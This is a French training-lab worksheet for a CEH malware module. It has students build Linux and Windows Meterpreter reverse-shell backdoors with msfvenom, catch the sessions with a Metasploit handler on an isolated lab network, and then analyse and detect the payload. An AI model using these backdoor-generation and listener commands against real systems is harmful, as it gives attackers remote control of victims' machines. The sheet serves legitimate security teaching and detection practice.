# Jour 07 : Malware Threats

**Durée** : 2h · **Niveau** : Intermédiaire · **Module CEH 7**

## Objectifs
- Appliquer le Module 7 (`7.Malware Threats.pdf`) : virus, vers, trojans, chaîne d'infection.
- Fabriquer un payload avec `msfvenom` et obtenir une session Meterpreter en environnement contrôlé (`Chapter 7 - Practical 1.txt`, `Practical 2.txt`).
- Analyser le binaire généré (reconnaissance uniquement, pas de diffusion).

## Environnement
Kali uniquement, en réseau Host-Only. **Ne jamais héberger, envoyer ou exécuter ce binaire hors de ton lab.**

## Étapes
1. **Backdoor Linux (ELF) en local** (`Chapter 7 - Practical 1.txt`, adapté réseau local) :
   ```bash
   sudo msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<IP_Kali> LPORT=4444 --platform linux -f elf -o test.elf
   file test.elf
   ```
2. **Listener** :
   ```bash
   sudo msfconsole
   use exploit/multi/handler
   set payload linux/x64/meterpreter/reverse_tcp
   set LHOST <IP_Kali>
   set LPORT 4444
   exploit
   ```
3. Transfère `test.elf` vers une 2e VM de ton lab (Metasploitable ou Ubuntu), exécute-le **volontairement**, observe la session Meterpreter côté Kali.
4. **Backdoor Windows (exe)** (`Chapter 7 - Practical 2.txt`), si tu as une VM Windows de test :
   ```bash
   sudo msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP_Kali> LPORT=4445 -f exe --platform windows -a x64 -o test.exe
   ```
5. **Analyse statique rapide** (prépare le jour 25) : `file test.elf`, `strings test.elf | head -40`, `md5sum test.elf` / `sha256sum test.elf`. Compare la signature sur VirusTotal **sans l'y envoyer** si le fichier contenait des données sensibles (ici il n'y en a pas).
6. **Détection** : relance un antivirus/EDR si tu en as un sur la VM cible, ou vérifie dans les logs (`auditd`, `journalctl`) la trace de l'exécution.

## Questions
1. Quelle différence entre virus, ver et trojan ?
2. Pourquoi un reverse shell (la cible se connecte vers l'attaquant) traverse-t-il plus facilement un pare-feu qu'un bind shell ?
3. Quels indicateurs (fichier, réseau, processus) permettraient de détecter ce payload sur une machine réelle ?

## Livrable (rapport)
- Commande `msfvenom` utilisée et capture du fichier généré (`file`, hash).
- Preuve de la session Meterpreter obtenue.
- Résultat de l'analyse statique (`strings`, hash).
- Liste de 3 indicateurs de compromission (IOC) pour ce payload.
- Réponses aux 3 questions.

## Rappel
Ce TP illustre une technique offensive à des fins pédagogiques strictement internes au lab. Créer et diffuser un malware contre un système sans autorisation écrite est un délit.
